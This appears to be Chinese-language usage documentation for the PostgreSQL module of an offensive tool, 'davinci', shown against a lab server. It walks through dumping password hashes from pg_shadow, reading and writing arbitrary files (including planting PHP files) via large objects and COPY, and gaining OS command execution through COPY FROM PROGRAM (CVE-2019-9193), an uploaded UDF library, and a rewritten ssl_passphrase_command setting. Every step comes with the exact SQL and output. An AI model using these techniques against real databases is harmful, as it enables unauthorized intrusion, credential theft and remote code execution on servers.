# PostgreSQL



## 功能总览



- 交互式命令行
- 非交互式命令
- 自动化信息收集
- 文件写入
- 文件读取
- 执行系统命令
- 创建目录
- 列目录





## 交互式命令行



```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql shell  -H 192.168.83.129 -P 5432 -p 123456
> select version()
2024/09/07 09:35:15 [info] execute sql: select version()
+--------------------------------+
|            VERSION             |
+--------------------------------+
| PostgreSQL 16.4 (Debian        |
| 16.4-1.pgdg120+1) on           |
| x86_64-pc-linux-gnu, compiled  |
| by gcc (Debian 12.2.0-14)      |
| 12.2.0, 64-bit                 |
+--------------------------------+
> exit
```





## 非交互式命令



```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql exec  -H 192.168.83.129 -P 5432 -p 123456 -c "select version()"
2024/09/07 09:36:27 [info] execute sql: select version()
+--------------------------------+
|            VERSION             |
+--------------------------------+
| PostgreSQL 16.4 (Debian        |
| 16.4-1.pgdg120+1) on           |
| x86_64-pc-linux-gnu, compiled  |
| by gcc (Debian 12.2.0-14)      |
| 12.2.0, 64-bit                 |
+--------------------------------+
```



## 自动化信息收集



收集逻辑如下：

- 获取版本信息
- 获取数据库用户列表
- 获取数据库支持的编程语言列表(pg_language)
- 获取database列表
- 遍历database获取所有schema（自动排除自带的database）
- 遍历所有schema获取所有table（自动排除自带的schemas）
- 获取每个table的结构，数据量以及前5行数据
- 获取所有扩展列表（pg_available_extensions）
- 获取数据库配置（pg_settings）



使用方式

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql auto_gather  -H 192.168.83.129 -P 5432 -p 123456
2024/09/07 09:45:54 [info] get version
2024/09/07 09:45:54 [info] execute sql: select version();
+--------------------------------+
|            VERSION             |
+--------------------------------+
| PostgreSQL 16.4 (Debian        |
| 16.4-1.pgdg120+1) on           |
| x86_64-pc-linux-gnu, compiled  |
| by gcc (Debian 12.2.0-14)      |
| 12.2.0, 64-bit                 |
+--------------------------------+
2024/09/07 09:45:54 [info] get users
2024/09/07 09:45:54 [info] execute sql: SELECT usename,passwd FROM pg_shadow;
+----------+---------------------------------------------------------------------------------------------------------------------------------------+
| USENAME  |                                                                PASSWD                                                                 |
+----------+---------------------------------------------------------------------------------------------------------------------------------------+
| postgres | SCRAM-SHA-256$4096:IgY4gbZGYJm+Izbd5oY/Sg==$mImJT90qIRjmncKZUF6AdNcPHrReGcQlx/jSviY4r0w=:tPjBnjvHwBErOD8XsO/XANg4t6np9BgmxC/DrG7k0kc= |
+----------+---------------------------------------------------------------------------------------------------------------------------------------+
2024/09/07 09:45:54 [info] get pg_language
2024/09/07 09:45:54 [info] execute sql: select * from pg_language
+-------+----------+----------+---------+--------------+---------------+-----------+--------------+--------+
|  OID  | LANNAME  | LANOWNER | LANISPL | LANPLTRUSTED | LANPLCALLFOID | LANINLINE | LANVALIDATOR | LANACL |
+-------+----------+----------+---------+--------------+---------------+-----------+--------------+--------+
|    12 | internal |       10 | false   | false        |             0 |         0 |         2246 |        |
|    13 | c        |       10 | false   | false        |             0 |         0 |         2247 |        |
|    14 | sql      |       10 | false   | true         |             0 |         0 |         2248 |        |
| 13568 | plpgsql  |       10 | true    | true         |         13565 |     13566 |        13567 |        |
+-------+----------+----------+---------+--------------+---------------+-----------+--------------+--------+
2024/09/07 09:45:54 [info] get databases
2024/09/07 09:45:54 [info] execute sql: SELECT datname FROM pg_catalog.pg_database;
+-----------+
|  DATNAME  |
+-----------+
| postgres  |
| template1 |
| template0 |
+-----------+
2024/09/07 09:45:54 [info] exclude database(built-in): template1,template0
2024/09/07 09:45:54 [info] get current database
2024/09/07 09:45:54 [info] execute sql: select current_database();
+------------------+
| CURRENT DATABASE |
+------------------+
| postgres         |
+------------------+
2024/09/07 09:45:54 [info] get database size: postgres
2024/09/07 09:45:54 [info] execute sql: SELECT pg_size_pretty( pg_database_size('postgres') );
+----------------+
| PG SIZE PRETTY |
+----------------+
| 7484 kB        |
+----------------+
2024/09/07 09:45:54 [info] get schemas
2024/09/07 09:45:54 [info] execute sql: SELECT schema_name,catalog_name,sql_path FROM information_schema.schemata;
+--------------------+--------------+----------+
|    SCHEMA NAME     | CATALOG NAME | SQL PATH |
+--------------------+--------------+----------+
| public             | postgres     |          |
| information_schema | postgres     |          |
| pg_catalog         | postgres     |          |
| pg_toast           | postgres     |          |
+--------------------+--------------+----------+
2024/09/07 09:45:54 [info] exclude schemas(built-in): pg_toast,pg_temp_1,pg_toast_temp_1,pg_catalog,information_schema
2024/09/07 09:45:54 [info] [info] get tables in public
2024/09/07 09:45:54 [info] execute sql: SELECT table_name from information_schema.tables where table_schema='public'
+------------+
| TABLE NAME |
+------------+
+------------+
2024/09/07 09:45:54 [info] get extensions
2024/09/07 09:45:54 [info] execute sql: select * from pg_available_extensions
+--------------------+-----------------+-------------------+--------------------------------+
|        NAME        | DEFAULT VERSION | INSTALLED VERSION |            COMMENT             |
+--------------------+-----------------+-------------------+--------------------------------+
| autoinc            |             1.0 |                   | functions for autoincrementing |
| ...                |                 |                   | ...                            |
+--------------------+-----------------+-------------------+--------------------------------+
2024/09/07 09:45:56 [info] get pg settings
2024/09/07 09:45:56 [info] execute sql: select name,setting from pg_settings
+---------------------------------------------+------------------------------------------+
|                    NAME                     |                 SETTING                  |
+---------------------------------------------+------------------------------------------+
| allow_in_place_tablespaces                  | off                                      |
| ...                                         | ...                                      |
+---------------------------------------------+------------------------------------------+
```





## 文件写入



支持两种写文件的方式：

- lo_export
- copy to

两种写文件均支持两个参数来指定写入内容：

- `-C`：直接在命令行指定写入内容
- `-s`：指定源文件路径，程序会读取本地文件来作为写入内容

推荐优先选择lo_export来写文件



### lo_export写文件



- 支持相对路径，默认路径是/var/lib/postgresql/data/
- 支持二进制写入
- 支持覆盖已有文件
- 支持多行文件



使用方式

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql writefile --lo_export -H 192.168.83.129 -P 5432 -p 123456 -s 1.php -t /tmp/1.php
2024/09/07 10:56:13 [info] execute sql: select count(*) from pg_largeobject where loid=172132
2024/09/07 10:56:13 [info] lo_export write file
2024/09/07 10:56:13 [info] execute sql: select lo_from_bytea(172132,decode('3c3f70687020706870696e666f28293b203f3e0a','hex'));
2024/09/07 10:56:13 [info] execute sql: select lo_export(172132, '/tmp/1.php');
2024/09/07 10:56:13 [info] write success
2024/09/07 10:56:13 [info] execute sql: select lo_unlink(172132)
```



也可以选择`-C`来直接指定写入内容

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql writefile --lo_export -H 192.168.83.129 -P 5432 -p 123456 -C '<?php phpinfo(); ?>' -t /tmp/2.php
2024/09/07 10:59:00 [info] execute sql: select count(*) from pg_largeobject where loid=139935
2024/09/07 10:59:00 [info] lo_export write file
2024/09/07 10:59:00 [info] execute sql: select lo_from_bytea(139935,decode('3c3f70687020706870696e666f28293b203f3e','hex'));
2024/09/07 10:59:00 [info] execute sql: select lo_export(139935, '/tmp/2.php');
2024/09/07 10:59:00 [info] write success
2024/09/07 10:59:00 [info] execute sql: select lo_unlink(139935)
```



### copy to写文件



copy to只能写单行文件，因为所有换行符都会被转义，推荐优先使用lo_export。



使用方式

```BASH
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql writefile --copy_to -H 192.168.83.129 -P 5432 -p 123456 -C '<?php phpinfo(); ?>'  -t /tmp/3.php
2024/09/07 11:01:04 [info] copy to write file
2024/09/07 11:01:04 [info] execute sql: copy (select convert_from(decode('3c3f70687020706870696e666f28293b203f3e','hex'),'utf-8')) to '/tmp/3.php';
2024/09/07 11:01:04 [info] write success
```





## 文件读取



支持三种方式读取文件

- lo_import
- pg_read_file
- copy from



三种读取文件的方式均支持`--hex`参数，当输入该参数后，读取的文件内容自动使用hex编码，常用于读取二进制文件的场景



### lo_import读取文件

- 只要有权限读即可，不限制目录
- 可以读取二进制文件



```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql readfile --lo_import -H 192.168.83.129 -P 5432 -p 123456  -t /tmp/1.php
2024/09/07 11:19:04 [info] read file by lo_import()
2024/09/07 11:19:04 [info] execute sql: select count(*) from pg_largeobject where loid=083516
2024/09/07 11:19:04 [info] execute sql: select lo_import('/tmp/1.php',083516);
2024/09/07 11:19:04 [info] execute sql: select data from pg_largeobject where loid=083516
2024/09/07 11:19:04 [info] execute sql: select lo_unlink(083516)
<?php phpinfo(); ?>
```



可以增加`--hex`参数编码读取结果

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql readfile --lo_import -H 192.168.83.129 -P 5432 -p 123456  -t /tmp/1.php --hex
2024/09/07 11:19:39 [info] read file by lo_import()
2024/09/07 11:19:39 [info] execute sql: select count(*) from pg_largeobject where loid=164009
2024/09/07 11:19:39 [info] execute sql: select lo_import('/tmp/1.php',164009);
2024/09/07 11:19:39 [info] execute sql: select encode(data,'hex') from pg_largeobject where loid=164009
2024/09/07 11:19:39 [info] execute sql: select lo_unlink(164009)
3c3f70687020706870696e666f28293b203f3e0a
```



### pg_read_file读取文件



- 在部分版本下，只能访问data_directory和log_directory配置指向目录下的文件。

```
select current_setting('data_directory')
select current_setting('log_directory')
```



使用方式

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql readfile --pg_read -H 192.168.83.129 -P 5432 -p 123456  -t /tmp/1.php
2024/09/07 11:24:13 [info] read file by pg_read_file
2024/09/07 11:24:13 [info] execute sql: select pg_read_file('/tmp/1.php')
<?php phpinfo(); ?>
```



### copy from 读取文件



```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql readfile --copy_from -H 192.168.83.129 -P 5432 -p 123456  -t /tmp/1.php
2024/09/07 11:25:19 [info] read file by copy from
2024/09/07 11:25:19 [info] [info] get tables in postgres
2024/09/07 11:25:19 [info] execute sql: SELECT table_name from information_schema.tables where table_schema='postgres'
2024/09/07 11:25:19 [info] execute sql: create table IqOhlvlLoU(data TEXT);
2024/09/07 11:25:19 [info] execute sql: copy IqOhlvlLoU from '/tmp/1.php';
2024/09/07 11:25:19 [info] execute sql: select data from IqOhlvlLoU
2024/09/07 11:25:19 [info] execute sql: drop table IqOhlvlLoU;
<?php phpinfo(); ?>
```





## 执行系统命令



支持三种方式执行系统命令：

- CVE-2019-9193 / copy from program
- UDF
- ssl_passphrase_command



推荐优先使用CVE-2019-9193（copy from program）方式来执行系统命令



### CVE-2019-9193（copy from program） 执行系统命令



虽然被分配了CVE编号（tag为disputed），但PostgreSQL官方并不认为该利用方式为安全漏洞，而是正常的功能需求，详情可参考：[PostgreSQL: CVE-2019-9193: Not a Security Vulnerability](https://www.postgresql.org/about/news/cve-2019-9193-not-a-security-vulnerability-1935/)



因此该利用方式从9.3版本开始（提供copy from语句），一直到目前最版版本16都是有效的。



```
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql osshell --cve-2019-9193 -H 192.168.83.129 -P 5432 -p 123456
> pwd
2024/09/07 14:02:36 [info] [info] get tables in postgres
2024/09/07 14:02:36 [info] execute sql: SELECT table_name from information_schema.tables where table_schema='postgres'
2024/09/07 14:02:36 [info] execute sql: CREATE TABLE LCQUfcYtqd(output text);
2024/09/07 14:02:36 [info] execute sql: COPY LCQUfcYtqd FROM PROGRAM 'pwd';
2024/09/07 14:02:36 [info] execute sql: select output from LCQUfcYtqd
2024/09/07 14:02:36 [info] execute sql: DROP TABLE IF EXISTS LCQUfcYtqd;
/var/lib/postgresql/data
```



类似地，你也可以`--no-interactive`参数非交互式执行单条命令

```
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql osshell --cve-2019-9193 -H 192.168.83.129 -P 5432 -p 123456 --no-interactive -c "pwd" --silent
/var/lib/postgresql/data
```



### UDF 执行系统命令



在第一次加载UDF时，需要先上传动态链接库并创建UDF，退出后不会主动删除UDF。

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql osshell --udf -H 192.168.83.129 -P 5432 -p 123456
> pwd
2024/09/07 14:13:14 [info] execute sql: select * from pg_proc where proname='sys_eval'
2024/09/07 14:13:14 [info] execute sql: show server_version
2024/09/07 14:13:14 [info] execute sql: select version()
2024/09/07 14:13:14 [info] os: linux , platform: x86_64, version: 16.4 (Debian 16.4-1.pgdg120+1)
2024/09/07 14:13:14 [info] main version:  16
2024/09/07 14:13:14 [info] execute sql: select current_setting('data_directory')
2024/09/07 14:13:14 [info] execute sql: select count(*) from pg_largeobject where loid=079233
2024/09/07 14:13:14 [info] lo_export write file
2024/09/07 14:13:14 [info] execute sql: select lo_from_bytea(079233,decode('74....','hex'));
2024/09/07 14:13:14 [info] execute sql: select lo_export(079233, '/var/lib/postgresql/data/BodhUbRg.so');
2024/09/07 14:13:14 [info] write success
2024/09/07 14:13:14 [info] execute sql: select lo_unlink(079233)
2024/09/07 14:13:14 [info] execute sql: create or replace function sys_eval(text) returns text as '/var/lib/postgresql/data/BodhUbRg.so','sys_eval' language c strict;
2024/09/07 14:13:14 [info] execute sql: select sys_eval('pwd')
/var/lib/postgresql/data
> whoami
2024/09/07 14:13:24 [info] execute sql: select * from pg_proc where proname='sys_eval'
2024/09/07 14:13:24 [info] execute sql: select sys_eval('whoami')
postgres
```



你可以通过如下方式删除UDF：

```
./davinci pgsql exec -H 192.168.83.129 -u postgres -p myPass@123 -c "drop function sys_eval"
```

在PostgreSQL 8.2 及之后，会对链接库进行校验（10之前每个小版本校验，10之后每个大版本校验），因此每个版本都需要独立编译链接库，工具已内置了Linux下的多个版本的UDF链接库，并且会自动收集信息来选择对应的链接库。

- X86_64：8.2-8.4，9.0-9.6，10-16 
- X86_32：8.2-8.4，9.0-9.6，10-15
- ARM64：9.1-9.6，10-16



如果你的目标并不在预置列表中，可以参考如下扩展编译方式：

1. 找到目标版本，下载对应的postgresql-server-dev
2. 将/davinci/lib/postgresql/eval.c上传到编译机器
3. 运行编译命令，其中/usr/include/postgresql/10/server目录是postgres.h头文件的所在目录

```
gcc -Wall -I/usr/include/postgresql/10/server -Os -shared eval.c -fPIC -o lib_postgresqludf_sys_eval_exec.so
```

操作可参考：[Compiling Postgres library for exploiting UDF to RCE | by niraj choubey | InfoSec Write-ups (infosecwriteups.com)](https://infosecwriteups.com/compiling-postgres-library-for-exploiting-udf-to-rce-d8cfd197bdf9)





### ssl_passphrase_command 执行系统命令



参考：[SQL Injection and Postgres - An adventure to eventual RCE (pulsesecurity.co.nz)](https://pulsesecurity.co.nz/articles/postgres-sqli)



原理：当postgresql.conf配置了 ssl_passphrase_command 时，在获取SSL文件的密码时会调用该配置指定的命令。 上传 pem，key 到目标服务器上，读取并覆盖配置文件，重载配置文件时将执行命令。 



利用条件：

- 需要知道 PG_VERSION 文件的位置 (不是 PG_VERSION 文件也行,pgsql限制私钥文件权限必须是0600才能够加载，理论上pgsql目录下所有0600权限的文件都是可以的,但覆盖后影响较小的就 PG_VERSION 了)，默认就在conf目录，比较容易读到
- pg version >= 11，11开始才支持ssl_passphrase_command命令



注意，该方式执行命令无回显。



利用方式：

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql osshell --ssl_passpharse -H 192.168.83.129 -P 5432 -p 123456 -c "touch /tmp/ssl_passpharse_test.txt"
2024/09/07 16:06:47 [info] execute sql: show server_version
2024/09/07 16:06:47 [info] read file by lo_import()
2024/09/07 16:06:47 [info] execute sql: select count(*) from pg_largeobject where loid=724369
2024/09/07 16:06:47 [info] execute sql: select lo_import('/etc/ssl/private/ssl-cert-snakeoil.key',724369);
2024/09/07 16:06:47 [info] execute sql: select data from pg_largeobject where loid=724369
2024/09/07 16:06:47 [info] execute sql: select lo_unlink(724369)
2024/09/07 16:06:47 [info] execute sql: select current_setting('data_directory')
2024/09/07 16:06:47 [info] execute sql: select count(*) from pg_largeobject where loid=591751
2024/09/07 16:06:47 [info] lo_export write file
2024/09/07 16:06:47 [info] execute sql: select lo_from_bytea(591751,decode('...','hex'));
2024/09/07 16:06:47 [info] execute sql: select lo_export(591751, '/var/lib/postgresql/data/PG_VERSION');
2024/09/07 16:06:47 [info] write success
2024/09/07 16:06:47 [info] execute sql: select lo_unlink(591751)
2024/09/07 16:06:47 [info] execute sql: select setting from pg_settings where name='config_file'
2024/09/07 16:06:47 [info] config_file:  /var/lib/postgresql/data/postgresql.conf
2024/09/07 16:06:47 [info] read file by pg_read_file
2024/09/07 16:06:47 [info] execute sql: select pg_read_file('/var/lib/postgresql/data/postgresql.conf')
2024/09/07 16:06:47 [info] execute sql: select count(*) from pg_largeobject where loid=080308
2024/09/07 16:06:47 [info] lo_export write file
2024/09/07 16:06:47 [info] execute sql: select lo_from_bytea(080308,decode('...','hex'));
2024/09/07 16:06:47 [info] execute sql: select lo_export(080308, '/var/lib/postgresql/data/postgresql.conf');
2024/09/07 16:06:47 [info] write success
2024/09/07 16:06:47 [info] execute sql: select lo_unlink(080308)
2024/09/07 16:06:47 [info] execute sql: select pg_reload_conf();
2024/09/07 16:06:47 [info] exec success
```





## 创建目录



参考：https://www.yulegeyu.com/2020/11/16/Postgresql-Superuser-SQL%E6%B3%A8%E5%85%A5-RCE%E4%B9%8B%E6%97%85/

利用条件 

- 目标已经配置了 logging_collector = on （默认关闭）



原理：当PostgreSQL开启了日志服务后，修改postgresql.conf中的log_directory指定日志存储目录，当目录不存在时会被创建



利用方式

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql mkdir -H 192.168.83.129 -P 5432 -p 123456 -t /tmp/test
2024/09/07 16:46:13 [info] execute sql: select setting from pg_settings where name='logging_collector'
2024/09/07 16:46:13 [info] execute sql: select setting from pg_settings where name='config_file'
2024/09/07 16:46:13 [info] config_file:  /var/lib/postgresql/data/postgresql.conf
2024/09/07 16:46:13 [info] read file by pg_read_file
2024/09/07 16:46:13 [info] execute sql: select pg_read_file('/var/lib/postgresql/data/postgresql.conf')
2024/09/07 16:46:13 [info] execute sql: select count(*) from pg_largeobject where loid=945798
2024/09/07 16:46:13 [info] lo_export write file
2024/09/07 16:46:13 [info] execute sql: select lo_from_bytea(945798,decode('...','hex'));
2024/09/07 16:46:14 [info] execute sql: select lo_export(945798, '/var/lib/postgresql/data/postgresql.conf');
2024/09/07 16:46:14 [info] write success
2024/09/07 16:46:14 [info] execute sql: select lo_unlink(945798)
2024/09/07 16:46:14 [info] execute sql: select pg_reload_conf();
2024/09/07 16:46:14 [info] execute sql: select setting from pg_settings where name='log_directory'
2024/09/07 16:46:14 [info] execute sql: select count(*) from pg_largeobject where loid=660165
2024/09/07 16:46:14 [info] execute sql: select lo_import('/tmp/test',660165);
2024/09/07 16:46:14 [info] mkdir dir success
```



注意，该利用方式会修改数据库的日志存储目录。



## 列目录



利用pg_ls_dir函数列目录

```bash
┌──(root㉿kali)-[~/tools]
└─# ./davinci pgsql lsdir  -H 192.168.83.129 -P 5432 -p 123456  -t /
2024/09/07 16:31:44 [info] list dir by pg_ls_dir
2024/09/07 16:31:44 [info] execute sql: select pg_ls_dir('/')
+----------------------------+
|         PG LS DIR          |
+----------------------------+
| home                       |
| media                      |
| sys                        |
| sbin                       |
| var                        |
| mnt                        |
| etc                        |
| dev                        |
| lib                        |
| bin                        |
| usr                        |
| run                        |
| boot                       |
| tmp                        |
| proc                       |
| opt                        |
| lib64                      |
| srv                        |
| root                       |
| .dockerenv                 |
| docker-entrypoint-initdb.d |
+----------------------------+
```


